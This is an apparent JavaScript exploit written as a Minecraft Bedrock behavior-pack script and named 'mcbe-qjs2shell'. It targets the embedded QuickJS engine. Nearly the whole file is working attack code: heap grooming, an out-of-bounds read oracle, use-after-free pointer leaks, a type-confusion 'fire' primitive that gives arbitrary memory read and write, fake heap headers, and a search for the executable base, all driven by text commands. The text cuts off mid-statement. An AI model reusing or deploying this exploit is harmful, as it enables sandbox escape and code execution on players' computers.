import { world, system } from "@minecraft/server";

const G = globalThis;

const DIAGNOSTIC = false;
function say(s) {
  if (DIAGNOSTIC) {
    try {
      console.warn("[diag] " + s);
    } catch (e) {}
  }
}
function stage(s) {
  try {
    console.warn("[qjsrce] " + s);
  } catch (e) {}
}

function auRestore() {
  try {
    if (G.restored) return "done";
    if (!G.sb || !G.hv) return "nosb";
    const sb = G.sb,
      ctlIdx = sb.ctlIdx,
      roamIdx = sb.roamIdx,
      o = sb.o,
      S = sb.S;
    if (
      typeof ctlIdx !== "number" ||
      typeof roamIdx !== "number" ||
      typeof o !== "number"
    )
      return "bad";
    if (typeof sb.c0 !== "number") return "noc0";
    G.restored = true; // one sweep per boot: a retry after a partial sweep hits dead views
    const ctl = new Uint8Array(G.hv[ctlIdx]); // controller window [S,S+0x400)
    const ADO = o + 0x20; // roamer JSAB data field, in-window
    function aim(a) {
      for (let i = 0; i < 8; i++)
        ctl[ADO + i] = Number((a >> BigInt(8 * i)) & 0xffn);
    }
    function rdwin(a, n) {
      aim(a);
      return new Uint8Array(G.hv[roamIdx], 0, n);
    }
    function wrq(a, v) {
      aim(a);
      new DataView(G.hv[roamIdx]).setBigUint64(0, v, true);
    }
    function wr8b(a, v) {
      aim(a);
      new DataView(G.hv[roamIdx]).setUint8(0, v);
    }
    const roamerDA = S + BigInt(ADO); // roamer's JSAB data field address
    const ctlDA = S + BigInt(sb.c0) + 0x38n; // controller's (fire geometry F+0x20)
    // sweep the CURRENT boot's region AND every recorded fired
    // leak-region (G.fireRegions): miss rounds repointed vic JSAB data fields
    // in those regions too. Each region uses its own S page for the
    // fire-payload decision rule, so the wrong fields are never NULLed.
    const regions = [{ S: S, p0: sb.p0 }];
    try {
      if (G.fireRegions)
        for (const fr of G.fireRegions) regions.push({ S: fr.S, p0: fr.p0 });
    } catch (e) {}
    const found = [];
    for (const rg of regions) {
      let lo = rg.S,
        hi = rg.S; // sweep the sequential pair region
      try {
        if (rg.p0 && rg.p0 > 0x10000n) {
          if (rg.p0 < lo) lo = rg.p0;
          if (rg.p0 > hi) hi = rg.p0;
        }
      } catch (e) {}
      lo = (lo - 0x2800n) & ~0xffn;
      hi = hi + 0x2800n;
      for (let a = lo; a < hi; a += 0x380n) {
        // 0x400 windows, 0x80 overlap
        let w;
        try {
          w = rdwin(a, 0x400);
        } catch (e) {
          continue;
        }
        for (let q = 0; q + 0x28 <= 0x400; q++) {
          if (
            (w[q] === 1 || w[q] === 2) &&
            w[q + 1] === 0 &&
            w[q + 2] === 0 &&
            w[q + 3] === 0 &&
            w[q + 4] !== 0 &&
            w[q + 5] === 0 &&
            w[q + 6] === 0 &&
            w[q + 7] === 0 &&
            w[q + 0x18] === 0 &&
            w[q + 0x19] === 4 &&
            w[q + 0x1a] === 0 &&
            w[q + 0x1b] === 0 &&
            w[q + 0x1c] === 0 &&
            w[q + 0x1d] === 0 &&
            w[q + 0x1e] === 0 &&
            w[q + 0x1f] === 0
          ) {
            let d = 0n;
            for (let t = 7; t >= 0; t--)
              d = (d << 8n) | BigInt(w[q + 0x20 + t]);
            found.push({
              fa: a + BigInt(q),
              da: a + BigInt(q + 0x20),
              d: d,
              spage: rg.S & ~0xffn,
            });
          }
        }
      }
    }
    let fixed = 0,
      armed = 0,
      skipped = 0,
      kept = 0;
    const Spage = S & ~0xffn;
    for (const e of found) {
      // use the entry's own region page when recorded (E3)
      if (e.da === roamerDA || e.da === ctlDA) {
        skipped++;
        continue;
      }
      try {
        if (e.d !== 0n) {
          const inSpage =
            (e.d & ~0xffn) === (e.spage !== undefined ? e.spage : Spage);
          let vw3 = false;
          if (
            !inSpage &&
            e.d > 0x1000n &&
            e.d < 1n << 48n &&
            (e.d & 0xfn) === 0n
          ) {
            try {
              const h = rdwin(e.d, 4);
              vw3 =
                h[0] === 0x56 &&
                h[1] === 0x58 &&
                h[2] === 0x33 &&
                h[3] >= 0x30 &&
                h[3] <= 0x6f;
            } catch (er) {}
          }
          if (inSpage) {
            wrq(e.da, 0n);
            fixed++;
          } // free(NULL) is a no-op at teardown
          else if (vw3) {
            kept++;
          } else {
            kept++;
            say(
              "RESTORE kept foreign d=0x" +
                e.d.toString(16) +
                " at 0x" +
                e.da.toString(16),
            );
          }
        }
        if (rdwin(e.fa + 4n, 1)[0] !== 9) {
          wr8b(e.fa + 4n, 9);
          armed++;
        } // re-arm fake len
      } catch (er) {
        say("RESTORE entry EXC " + er);
      }
    }
    try {
      wrq(roamerDA, 0n);
      fixed++;
    } catch (er) {
      say("RESTORE roamer EXC " + er);
    }
    try {
      if (ctl[o + 4] !== 9) {
        ctl[o + 4] = 9;
        armed++;
      }
    } catch (er) {}
    let ctlFixed = 0;
    try {
      const off = Number(ctlDA - S); // controller's own field, in-window
      if (off >= 0 && off + 8 <= 0x400) {
        for (let i = 0; i < 8; i++) ctl[off + i] = 0;
        ctlFixed++;
      }
      const hoff = Number(ctlDA - 0x20n + 4n - S); // its fake header len
      if (hoff >= 0 && hoff < 0x400 && ctl[hoff] !== 9) {
        ctl[hoff] = 9;
        armed++;
      }
    } catch (er) {
      say("RESTORE ctl EXC " + er);
    }
    G.restore = {
      found: found.length,
      fixed: fixed,
      kept: kept,
      armed: armed,
      ctl: ctlFixed,
      skipped: skipped,
    };
    stage(
      "RESTORE found=" +
        found.length +
        " fixed=" +
        fixed +
        " kept=" +
        kept +
        " armed=" +
        armed +
        " ctl=" +
        ctlFixed +
        (G.fireRegions ? " regions=" + (G.fireRegions.length + 1) : ""),
    );
    try {
      if (G.restored) {
        G.retain = null;
        G.fireRegions = null;
      }
    } catch (e) {}
    return "ok";
  } catch (e) {
    stage("RESTORE EXC " + e);
    return "exc";
  }
}

const SCR = new ArrayBuffer(16);
const SCR_F = new Float64Array(SCR);
const SCR_U = new Uint32Array(SCR);
function b2f(lo, hi) {
  SCR_U[0] = lo >>> 0;
  SCR_U[1] = hi >>> 0;
  return SCR_F[0];
}

function fireAddLoc(poison, payload) {
  let a = "AAAA";
  const g = function () {
    a = poison;
  };
  const o = {
    valueOf: function () {
      g();
      return payload;
    },
  };
  a += o;
  return a;
}

// the REAL oneLiner fire
function fireAddLoc3(poison) {
  var a = "AAAA";
  var g = function () {
    a = poison;
  };
  var o = {
    valueOf: function () {
      g();
      return "PP";
    },
  };
  a += o;
  return a;
}
function fireAddLoc4(poison, payload) {
  var a = "AAAA";
  var g = function () {
    a = poison;
  };
  var o = {
    valueOf: function () {
      g();
      return payload;
    },
  };
  a += o;
  return a;
}

function oobScan(ta, N) {
  for (let i = 0; i < 256; i++) {
    if (ta.lastIndexOf(i, -1e-20) === N) return i;
  }
  return -1;
}

function mk(n, m) {
  const ab = new ArrayBuffer(n);
  const v = new Uint8Array(ab);
  for (let i = 0; i < m.length; i++) v[i] = m.charCodeAt(i);
  return ab;
}

function runCmd(msgstr) {
  const msg = msgstr;
  if (!msg) return;
  const parts = msg.split(" ");
  const cmd = parts[0];
  try {
    function leakPhase2(target, R) {
      const cnt = {};
      G.leakCnts = G.leakCnts || [];
      const keep = G.sb2 && G.sb2.keep ? G.sb2.keep : [];
      for (let r = 0; r < R; r++) {
        let arr = [];
        for (let i = 0; i < 64; i++) arr.push([1.1, 2.2, target]);
        arr = null; // refcount-free all 64 VBs NOW (stale target content kept in the chunks)
        for (let sz = 0x21; sz <= 0x2a; sz++) {
          for (let k = 0; k < 3; k++) {
            const b = new ArrayBuffer(sz);
            const v = new Uint8Array(b);
            keep.push(b);
            for (let x = 0; x < 256; x++) {
              if (v.lastIndexOf(x, -1e-20) === sz) {
                const i = sz - 0x21;
                if (!cnt[i]) cnt[i] = {};
                cnt[i][x] = (cnt[i][x] || 0) + 1;
              }
            }
          }
        }
      }
      const modes = [];
      for (let i = 0; i < 10; i++) {
        let best = -1,
          bestc = 0,
          tot = 0;
        const c = cnt[i] || {};
        for (const k in c) {
          const x = parseInt(k, 10);
          if (c[k] > bestc) {
            bestc = c[k];
            best = x;
          }
          tot += c[k];
        }
        modes.push({ off: i, val: best, cnt: bestc, tot: tot });
      }
      G.leakCnts.push(cnt);
      return modes;
    }
    function ptrOf2(modes) {
      if (modes[7].val !== 249 || modes[8].val !== 255 || modes[9].val !== 255)
        return 0n;
      let v = 0n;
      for (let i = 6; i >= 0; i--) v = (v << 8n) | BigInt(modes[i].val);
      v = v << 8n;
      if (v === 0n || v >= 1n << 48n) return 0n;
      return v;
    }
    switch (cmd) {
      case "ppath": {
        try {
          const p = parts.slice(1);
          G.pp = G.pp || {};
          const ctlIdx = parseInt(p[0], 10),
            roamIdx = parseInt(p[1], 10);
          const ADO = parseInt(p[2], 10),
            S = BigInt("0x" + p[3]),
            markerAddr = BigInt("0x" + p[4]);
          const ctl = new Uint8Array(G.hv[ctlIdx]);
          const aim = (a) => {
            for (let i = 0; i < 8; i++)
              ctl[ADO + i] = Number((a >> BigInt(8 * i)) & 0xffn);
          };
          const rd64l = (a) => {
            aim(a);
            return new DataView(G.hv[roamIdx]).getBigUint64(0, true);
          };
          const rdwinl = (a, n) => {
            aim(a);
            return new Uint8Array(G.hv[roamIdx], 0, n);
          };
          const mrObj = rd64l(markerAddr - 8n);
          const ctxP = rd64l(mrObj + 0x38n),
            rtP = ctxP !== 0n ? rd64l(ctxP + 0x20n) : 0n;
          say(
            "PPATH-TEST ctx=0x" +
              ctxP.toString(16) +
              " rt=0x" +
              rtP.toString(16) +
              " cfn=0x" +
              rd64l(mrObj + 0x40n).toString(16),
          );
          const b2 = (s) => {
            const r = [];
            for (let i = 0; i < s.length; i++) r.push(s.charCodeAt(i));
            return r;
          };
          const N1 = b2("behavior_packs/mcbe-qjs2shell"),
            N2 = b2("behavior_packs\\mcbe-qjs2shell");
          const findIn = (w, nd) => {
            const res = [];
            outer: for (let i = 0; i + nd.length <= w.length; i++) {
              for (let j = 0; j < nd.length; j++)
                if (w[i + j] !== nd[j]) continue outer;
              res.push(i);
            }
            return res;
          };
          const strAround = (hit) => {
            const lo = (hit - 0x100n) & ~0xffn;
            const w = rdwinl(lo, 0x400);
            const h = Number(hit - lo);
            let st = 0,
              en = 0x400;
            for (let i = h - 1; i >= 0; i--)
              if (w[i] === 0) {
                st = i + 1;
                break;
              }
            for (let i = h; i < 0x400; i++)
              if (w[i] === 0) {
                en = i;
                break;
              }
            let s = "";
            for (let i = st; i < en; i++) s += String.fromCharCode(w[i]);
            return s;
          };
          let absHit = null,
            nwin = 0,
            hits = 0;
          const pathAfterOK = (c) =>
            !(
              (c >= 0x41 && c <= 0x7a) ||
              (c >= 0x30 && c <= 0x39) ||
              c === 0x5f ||
              c === 0x2e ||
              c === 0x2d ||
              c === 0x2f
            );
          const extractAt = (hit) => {
            const nd = N1.length;
            const dw = rdwinl(hit - 0x120n, 0x120 + nd + 4);
            const end = 0x120 + nd;
            const cA = dw[end];
            if (cA !== 0 && !pathAfterOK(cA)) return null;
            let st = -1;
            for (let i = 0x120 - 3; i >= 0; i--) {
              const c = dw[i];
              if (
                c >= 0x41 &&
                c <= 0x7a &&
                dw[i + 1] === 0x3a &&
                dw[i + 2] === 0x2f
              ) {
                st = i;
                break;
              }
            }
            if (st < 0) return null;
            if (end - st < 40 || end - st > 0x200) return null;
            let s = "";
            for (let i = st; i < end; i++) {
              const c = dw[i];
              if (c < 0x20 || c > 0x7e) return null;
              s += String.fromCharCode(c);
            }
            if (s.indexOf("com.mojang") < 0 && s.indexOf("minecraftWorlds") < 0)
              return null;
            if (s.indexOf("QJSRCE_SRC") >= 0) return null;
            return s;
          };
          const wins = [];
          if (rtP > 0x10000n) {
            wins.push([rtP, rtP + 0xc00000n]);
            wins.push([rtP - 0x400000n, rtP]);
          }
          // no exe base here: reuse the fin's launcher RVA logic
          const cfn0 = rd64l(mrObj + 0x40n);
          let base = 0n;
          for (let a = cfn0 & ~0xffffn; a > 0n; a -= 0x10000n) {
            const mm = rdwinl(a, 2);
            if (mm[0] === 0x4d && mm[1] === 0x5a) {
              base = a;
              break;
            }
          }
          if (base !== 0n) wins.push([base + 0x12800000n, base + 0x12900000n]);
          say("PPATH-TEST exe base=0x" + base.toString(16));
          for (const w of wins) {
            for (let a = w[0]; a < w[1]; a += 0x380n) {
              if (a < 0x10000n) break;
              let v;
              try {
                v = rdwinl(a, 0x400);
              } catch (e) {
                continue;
              }
              nwin++;
              for (const off of findIn(v, N1)) {
                hits++;
                const s = extractAt(a + BigInt(off));
                if (s !== null && absHit === null) {
                  absHit = s;
                  say(
                    "PPATH-TEST ABS @" +
                      (a + BigInt(off)).toString(16) +
                      " [" +
                      s +
                      "]",
                  );
                } else if (hits <= 6)
                  say(
                    "PPATH-TEST HIT(no-anchor) @" +
                      (a + BigInt(off)).toString(16),
                  );
              }
              if (absHit !== null) break;
            }
            if (absHit !== null) break;
          }
          say(
            "PPATH-TEST done windows=" +
              nwin +
              " hits=" +
              hits +
              " mode=" +
              (absHit ? "abs" : "fallback") +
              (absHit ? " path=" + absHit : ""),
          );
          G.pp.absHit = absHit;
        } catch (e) {
          say("PPATH-TEST EXC " + e);
        }
        break;
      }

      case "ping": {
        stage("PONG quiesce=" + (AU.quiesce ? 1 : 0));
        break;
      }

      case "mk": {
        const n = parseInt(parts[1], 10);
        const mk2 = parts[2] || "Z651";
        if (!G.mks) G.mks = [];
        const ab = new ArrayBuffer(n);
        const v = new Uint8Array(ab);
        for (let i = 0; i < Math.min(8, mk2.length); i++)
          v[i] = mk2.charCodeAt(i);
        G.mks.push({ ab, n });
        say("MK n=" + n + " idx=" + (G.mks.length - 1));
        break;
      }

      // OOB byte oracle on a fresh TA(N): reads stale byte at chunk offset N
      case "oobb": {
        const n = parseInt(parts[1], 10);
        const ta = new Uint8Array(n);
        say("OOBB n=" + n.toString(16) + " byte=" + oobScan(ta, n));
        break;
      }

      // leak stage 1: s3 = 16-char string (class 0x30); arrLeak values buffer 0x30
      case "leak1": {
        G.s3 = "CCCCCCCCCCCCCCCC";
        G.arrLeak = [1.1, 2.2, G.s3]; // e2 = {u=s3ptr, tag=-7}
        say("LEAK1 armed");
        break;
      }
      // leak stage 3: sequential TA(N) reads at chunk offsets 0x21..0x27 of the reused chunk
      case "leak3": {
        const out = [];
        for (let n = 0x21; n <= 0x27; n++) {
          const ta = new Uint8Array(n);
          out.push(oobScan(ta, n));
        }
        say(
          "LEAK3 bytes21-27=" +
            out
              .map((x) => (x < 0 ? "??" : x.toString(16).padStart(2, "0")))
              .join(""),
        );
        break;
      }

      // groom: drain 0x30 freelist, s3 marker, atk array + vic AB back-to-back
      case "groom": {
        if (!G.drain) G.drain = [];
        for (let i = 0; i < 64; i++)
          G.drain.push(("000" + i).slice(-4) + "xxxxxxxxxxxxxxxx"); // 20 chars -> class 0x30
        G.atk = [1.5, 2.5, 3.5]; // values buffer malloc(0x30)
        G.atk[1] = b2f(0x41414141, 0x42424242); // e1 (not used by fire)
        G.atk[2] = b2f(0x00000001, 0x00000001); // e2.u = fake hdr: ref=1,len=1 @T+0x20
        G.vic = new ArrayBuffer(0x400);
        const vv = new Uint8Array(G.vic);
        vv[0] = 0x56;
        vv[1] = 0x49;
        vv[2] = 0x43;
        say("GROOM done (atk vals + vic)");
        break;
      }

      // fire Fhex payloadHex(6 bytes = X bytes 1..6): repoints vic's JSAB data to X (256-aligned)
      case "fire": {
        const Fh = parseInt(parts[1], 16);
        const ph = parts[2] || "";
        const bytes = [];
        for (let i = 0; i + 1 < ph.length; i += 2)
          bytes.push(parseInt(ph.substr(i, 2), 16));
        let payload = "";
        for (const b of bytes) payload += String.fromCharCode(b);
        const poison = b2f(Fh >>> 0, Math.floor(Fh / 4294967296));
        const r = fireAddLoc(poison, payload);
        say(
          "FIRE F=" +
            Fh.toString(16) +
            " plen=" +
            bytes.length +
            " tof=" +
            typeof r,
        );
        break;
      }

      // read/write via vic views at byteOffset
      case "rd": {
        const off = parseInt(parts[1] || "0", 10);
        const v = new Uint8Array(G.vic, off, 32);
        let s = "";
        for (let i = 0; i < 32; i++) s += v[i].toString(16).padStart(2, "0");
        say("RD " + s);
        break;
      }
      case "wr": {
        const off = parseInt(parts[1] || "0", 10);
        const ph = parts[2] || "";
        const v = new Uint8Array(G.vic, off, ph.length / 2);
        for (let i = 0; i + 1 < ph.length; i += 2)
          v[i / 2] = parseInt(ph.substr(i, 2), 16);
        say("WR ok " + ph.length / 2 + "B @" + off);
        break;
      }

      // ---- compat ----
      case "place": {
        G.pa = [];
        G.pb = [];
        for (let i = 0; i < 8; i++) {
          G.pa.push(mk(0x48, "P639a"));
          G.pb.push(mk(0x48, "P639b"));
        }
        say("PLACE-READY n=" + G.pa.length);
        break;
      }
      case "ab": {
        G.ab = new ArrayBuffer(0x8000);
        const v = new Uint8Array(G.ab);
        const m = "AB639MKq";
        for (let i = 0; i < 8; i++) v[i] = m.charCodeAt(i);
        v[0x1000] = 1;
        v[0x1004] = 0xfe8;
        v[0x1008] = 0;
        v[0x100c] = 0;
        say("AB-READY (fake hdr @+0x1000)");
        break;
      }
      case "wfake": {
        const Fh = parseInt(parts[1], 16);
        const poison = b2f(Fh >>> 0, Math.floor(Fh / 4294967296));
        const r = fireAddLoc(poison, "PP");
        const u = new Uint8Array(G.ab);
        say("WFAKE tof=" + typeof r + " ppidx=" + u[0x2000] + "," + u[0x2001]);
        break;
      }
      case "oob": {
        const t1 = new Uint8Array(0x48);
        let b1 = -1;
        for (let i = 0; i < 256; i++) {
          if (t1.lastIndexOf(i, -1e-20) === 0x48) {
            b1 = i;
            break;
          }
        }
        say("OOB u8(0x48)=" + b1);
        break;
      }
      case "leak4": {
        try {
          say("L4 GO");
          const mk = new Uint8Array(0x1234);
          for (let i = 0; i < 0x1234; i++) mk[i] = (i * 7 + 3) & 0xff;
          const s3 = "S".repeat(16);
          const N = 512,
            K = 8;
          const ARR = [];
          for (let i = 0; i < N; i++) ARR.push([1.1, 2.2, s3]);
          // free ALL values buffers at once, then immediately allocate probes
          // (no say() in between: the engine churns the same 0x30 bucket on this thread)
          for (let i = 0; i < N; i++) {
            delete ARR[i][0];
          }
          const rows = [];
          for (let sz = 0x20; sz <= 0x2f; sz++) {
            const probes = [];
            for (let k = 0; k < K; k++) {
              const ta = new Uint8Array(sz);
              let hit = -1;
              for (let v = 0; v < 256; v++) {
                if (ta.lastIndexOf(v, -1e-20) === sz) {
                  hit = v;
                  break;
                }
              }
              probes.push(hit);
            }
            rows.push(sz.toString(16) + ":" + probes.join(","));
          }
          G.l3 = { mk, s3, ARR, rows };
          say("L4 B1 " + rows.slice(0, 8).join(" | "));
          say("L4 B2 " + rows.slice(8).join(" | "));
        } catch (e) {
          say("L4 EXC " + e);
        }
        break;
      }
      case "leak5": {
        try {
          say("L5 GO");
          const mk = new Uint8Array(0x1234);
          for (let i = 0; i < 0x1234; i++) mk[i] = (i * 7 + 3) & 0xff;
          const s3 = "S".repeat(16);
          const R = 40,
            K = 3,
            BATCH = 8;
          for (let r = 0; r < R; r++) {
            const batch = [];
            for (let i = 0; i < BATCH; i++) batch.push([1.1, 2.2, s3]);
            for (let i = 0; i < BATCH; i++) {
              delete batch[i][0];
            }
            const row = [];
            for (let sz = 0x21; sz <= 0x2a; sz++) {
              const vals = [];
              for (let k = 0; k < K; k++) {
                const ta = new Uint8Array(sz);
                let hit = -1;
                for (let v = 0; v < 256; v++) {
                  if (ta.lastIndexOf(v, -1e-20) === sz) {
                    hit = v;
                    break;
                  }
                }
                vals.push(hit);
              }
              row.push(vals.join("."));
            }
            say("L5 R" + r + " " + row.join(","));
          }
          G.l5 = { mk, s3 };
          say("L5 DONE");
        } catch (e) {
          say("L5 EXC " + e);
        }
        break;
      }
      case "leak6": {
        try {
          say("L6 GO");
          const mk = new Uint8Array(0x1234);
          for (let i = 0; i < 0x1234; i++) mk[i] = (i * 7 + 3) & 0xff;
          const s3 = "S".repeat(16);
          const keep = [];
          const R = 30,
            K = 3,
            BATCH = 64;
          for (let r = 0; r < R; r++) {
            let tmp = [];
            for (let i = 0; i < BATCH; i++) tmp.push([1.1, 2.2, s3]);
            tmp = null; // refcount-free all BATCH arrays + values buffers, NO slow-conversion
            const row = [];
            for (let sz = 0x21; sz <= 0x2a; sz++) {
              const vals = [];
              for (let k = 0; k < K; k++) {
                const ta = new Uint8Array(sz);
                keep.push(ta); // keep alive: never recycle our own zeroed probe chunks
                let hit = -1;
                for (let v = 0; v < 256; v++) {
                  if (ta.lastIndexOf(v, -1e-20) === sz) {
                    hit = v;
                    break;
                  }
                }
                vals.push(hit);
              }
              row.push(vals.join("."));
            }
            say("L6 R" + r + " " + row.join(","));
          }
          G.l6 = { mk, s3, keep };
          say("L6 DONE");
        } catch (e) {
          say("L6 EXC " + e);
        }
        break;
      }
      case "leakx": {
        try {
          say("LXS");
          const s3 = "C".repeat(16);
          const arrs = [];
          for (let i = 0; i < 24; i++) arrs.push([1.1, 2.2, s3]);
          for (let i = 0; i < 24; i++) {
            delete arrs[i][0];
          }
          const out = [];
          for (let n = 0x21; n <= 0x27; n++) {
            const ta = new Uint8Array(n);
            let b = -1;
            for (let v = 0; v < 256; v++) {
              if (ta.lastIndexOf(v, -1e-20) === n) {
                b = v;
                break;
              }
            }
            out.push(b);
          }
          say("LXT " + out.join(","));
          const ab = new ArrayBuffer(0x2f);
          const f = new Float64Array(ab, 0x18, 1);
          const val = f[0];
          const sc = new ArrayBuffer(8);
          const si = new BigUint64Array(sc);
          const sf = new Float64Array(sc);
          let known = 0n;
          for (let i = 6; i >= 0; i--)
            known = (known << 8n) | BigInt(out[i] & 0xff);
          let b0 = -1;
          for (let c = 0; c < 256; c++) {
            si[0] = (BigInt(c) << 56n) | known;
            if (sf[0] === val) {
              b0 = c;
              break;
            }
          }
          G.lkbytes = out;
          G.lkb0 = b0;
          const hx = out
            .map((x) => (x & 0xff).toString(16).padStart(2, "0"))
            .join("");
          say("LX " + hx);
          say("LX0 " + b0.toString(16).padStart(2, "0"));
        } catch (e) {
          say("LEAKXEXC " + e);
        }
        break;
      }
      // ---- ucrtbase validation: fake-header fire with SEGMENT-HEAP entry ----
      // wucsetup: AB(0x8000) + marker "AB668MK" + fake JSString hdr @+0x1000 (ref=1,len=0xFE8)
      // + fake segment entry @+0xFF8 (units=0x100,ext=0,seg=0,type='u',flags=0x81)
      // -> ucrtbase _msize(F) = (0x100<<4)-0x18 = 0xFEE8; gate need=0x18+0xFE8+2+1=0x1003 OK
      // wuc Fhex: fire OP_add_loc with poison=F; write "PP" lands at F+0x18+0xFE8 = AB+0x2000
      case "wucsetup": {
        G.ab = new ArrayBuffer(0x8000);
        const v = new Uint8Array(G.ab);
        const m = "AB668MK";
        for (let i = 0; i < 7; i++) v[i] = m.charCodeAt(i);
        v[0x1000] = 1;
        v[0x1004] = 0xfe8 & 0xff;
        v[0x1005] = (0xfe8 >> 8) & 0xff;
        v[0x1006] = 0;
        v[0x1007] = 0; // ref_count=1, len=0xFE8
        v[0x1008] = 0;
        v[0x1009] = 0;
        v[0x100a] = 0;
        v[0x100b] = 0;
        v[0x100c] = 0;
        v[0x100d] = 0;
        v[0x100e] = 0;
        v[0x100f] = 0;
        // segment entry @0xFF8: units=0x0100 ext=0x0000 seg=0x0000 type=0x75 flags=0x81
        v[0xff8] = 0x00;
        v[0xff9] = 0x01;
        v[0xffa] = 0;
        v[0xffb] = 0;
        v[0xffc] = 0;
        v[0xffd] = 0;
        v[0xffe] = 0x75;
        v[0xfff] = 0x81;
        say("WUC-SETUP ok (fake hdr @+0x1000, seg entry @+0xFF8)");
        break;
      }
      case "wuc": {
        const Fh = parseInt(parts[1], 16);
        const poison = b2f(Fh >>> 0, Math.floor(Fh / 4294967296));
        const r = fireAddLoc(poison, "PP");
        const u = new Uint8Array(G.ab);
        say(
          "WUC tof=" +
            typeof r +
            " pp=" +
            u[0x2000] +
            "," +
            u[0x2001] +
            " ent=" +
            u[0xffe].toString(16) +
            "," +
            u[0xfff].toString(16),
        );
        break;
      }
      // ucrtbase fire with the REAL oneLiner + BigInt hex parsing
      case "wuc3": {
        const Fh = parts[1];
        const pb = new ArrayBuffer(8);
        new BigUint64Array(pb)[0] = BigInt("0x" + Fh.replace(/^0x/, ""));
        const r = fireAddLoc3(new Float64Array(pb)[0]);
        const u = new Uint8Array(G.ab);
        let idx = -1;
        for (let i = 0; i < u.length - 1; i++) {
          if (u[i] === 0x50 && u[i + 1] === 0x50) {
            idx = i;
            break;
          }
        }
        say(
          "WUC3 tof=" +
            typeof r +
            " ppidx=" +
            idx +
            " b2000=" +
            u[0x2000] +
            "," +
            u[0x2001] +
            " ent=" +
            u[0xffe].toString(16) +
            "," +
            u[0xfff].toString(16),
        );
        break;
      }
      case "leak2": {
        try {
          say("L2 GO");
          // marker first: calloc(0x1234) arms the cal6 tracer window
          const mk = new Uint8Array(0x1234);
          for (let i = 0; i < mk.length; i++) mk[i] = (i * 7 + 3) & 0xff;
          say("L2 MK");
          const s3 = "CCCCCCCCCCCCCCCC";
          const ARR = [];
          for (let i = 0; i < 24; i++) ARR.push([1.1, 2.2, s3]);
          say("L2 ARR " + ARR.length);
          for (let i = 0; i < 24; i++) {
            delete ARR[i][0];
          }
          say("L2 DEL");
          const TAs = [];
          const out = [];
          function rdByte(t, sz) {
            for (let v = 0; v < 256; v++) {
              if (t.lastIndexOf(v, -1e-20) === sz) return v;
            }
            return -1;
          }
          for (let sz = 0x21; sz <= 0x2f; sz++) {
            const t = new Uint8Array(sz);
            TAs.push(t);
            out.push(rdByte(t, sz));
          }
          let hx = "";
          for (const b of out)
            hx += (b < 0 ? "??" : b.toString(16).padStart(2, "0")) + " ";
          say("L2 BYTES " + hx);
          G.l2 = { mk, s3, ARR, TAs, out };
          say("L2 DONE");
        } catch (e) {
          say("L2EXC " + e);
        }
        break;
      }
      case "rwb1": {
        try {
          say("RWB1 GO");
          if (!G.rdrain) G.rdrain = [];
          for (let i = 0; i < 64; i++)
            G.rdrain.push(("rwb" + i + "xxxxxxxxxxxxxxxx").slice(0, 20));
          G.atk = [1.5, 2.5, 3.5];
          G.atk[1] = b2f(0x41414141, 0x42424242);
          G.atk[2] = b2f(0x00000001, 0x00000001);
          G.vic = new ArrayBuffer(0x400);
          const vv = new Uint8Array(G.vic);
          vv[0] = 0x56;
          vv[1] = 0x49;
          vv[2] = 0x43; // "VIC"
          const s3 = "S".repeat(16);
          G.s3 = s3;
          const BATCH = 64,
            R = 30,
            K = 3;
          const counts = {};
          if (!G.l6k) G.l6k = [];
          for (let r = 0; r < R; r++) {
            let tmp = [];
            for (let i = 0; i < BATCH; i++) tmp.push([1.1, 2.2, s3]);
            tmp = null;
            for (let sz = 0x21; sz <= 0x2a; sz++) {
              if (!counts[sz]) counts[sz] = {};
              for (let k = 0; k < K; k++) {
                const ta = new Uint8Array(sz);
                G.l6k.push(ta);
                const b = oobScan(ta, sz);
                if (b >= 0) counts[sz][b] = (counts[sz][b] || 0) + 1;
              }
            }
            if (r % 10 === 9) say("RWB1 R" + r);
          }
          const bytes = [];
          let certOK = true;
          const certExpect = { 0x28: 0xf9, 0x29: 0xff, 0x2a: 0xff };
          for (let sz = 0x21; sz <= 0x2a; sz++) {
            let best = -1,
              bestN = 0;
            for (const v in counts[sz]) {
              if (counts[sz][v] > bestN) {
                bestN = counts[sz][v];
                best = parseInt(v);
              }
            }
            if (sz <= 0x27) bytes.push(best);
            else if (best !== certExpect[sz]) certOK = false;
            say(
              "RWB1 MODE " +
                sz.toString(16) +
                " -> " +
                (best < 0 ? "??" : best.toString(16)) +
                " x" +
                bestN,
            );
          }
          G.rwb = { atk: G.atk, vic: G.vic, s3, bytes, certOK };
          say(
            "RWB1 DONE bytes=" +
              bytes
                .map((b) => (b < 0 ? "??" : b.toString(16).padStart(2, "0")))
                .join("") +
              " cert=" +
              certOK,
          );
        } catch (e) {
          say("RWB1 EXC " + e);
        }
        break;
      }
      case "rwb2": {
        try {
          if (!G.rwb) {
            say("RWB2 NO-RWB1");
            break;
          }
          const D = parts.length > 1 ? parseInt(parts[1], 10) : -0x40;
          const bytes = G.rwb.bytes;
          let base = 0n;
          for (let i = 6; i >= 0; i--)
            base = (base << 8n) | BigInt(bytes[i] & 0xff);
          base <<= 8n;
          say(
            "RWB2 D=" +
              D +
              " base=0x" +
              base.toString(16) +
              " cert=" +
              G.rwb.certOK,
          );
          const cands = [
            0x00, 0x10, 0x20, 0x30, 0x40, 0x50, 0x60, 0x70, 0x80, 0x90, 0xa0,
            0xb0, 0xc0, 0xd0, 0xe0, 0xf0,
          ];
          let done = false;
          for (const c of cands) {
            const s3full = base | BigInt(c);
            const F = s3full + BigInt(D);
            const X = s3full & ~0xffn;
            let payload = "";
            for (let bi = 1; bi <= 6; bi++)
              payload += String.fromCharCode(
                Number((X >> BigInt(8 * bi)) & 0xffn),
              );
            G.rwb.atk[2] = b2f(0x00000001, 0x00000001);
            const Flo = Number(F & 0xffffffffn),
              Fhi = Number((F >> 32n) & 0xffffffffn);
            const poison = b2f(Flo, Fhi);
            fireAddLoc(poison, payload);
            const off = Number(s3full & 0xffn);
            const v = new Uint8Array(G.rwb.vic, off, 40);
            let srun = 0;
            for (let i = 0x18; i < 40; i++) if (v[i] === 0x53) srun++;
            let hexs = "";
            for (let i = 0; i < 40; i++)
              hexs += v[i].toString(16).padStart(2, "0");
            say("RWB2 c=" + c.toString(16) + " srun=" + srun + " v=" + hexs);
            if (srun >= 8) {
              say(
                "RWB2 HIT c=" +
                  c.toString(16) +
                  " s3=0x" +
                  s3full.toString(16) +
                  " F=0x" +
                  F.toString(16),
              );
              const w = new Uint8Array(G.rwb.vic, off + 0x18, 1);
              w[0] = 0x4b;
              const ch0 = G.rwb.s3.charCodeAt(0);
              w[0] = 0x53;
              const ch0b = G.rwb.s3.charCodeAt(0);
              say(
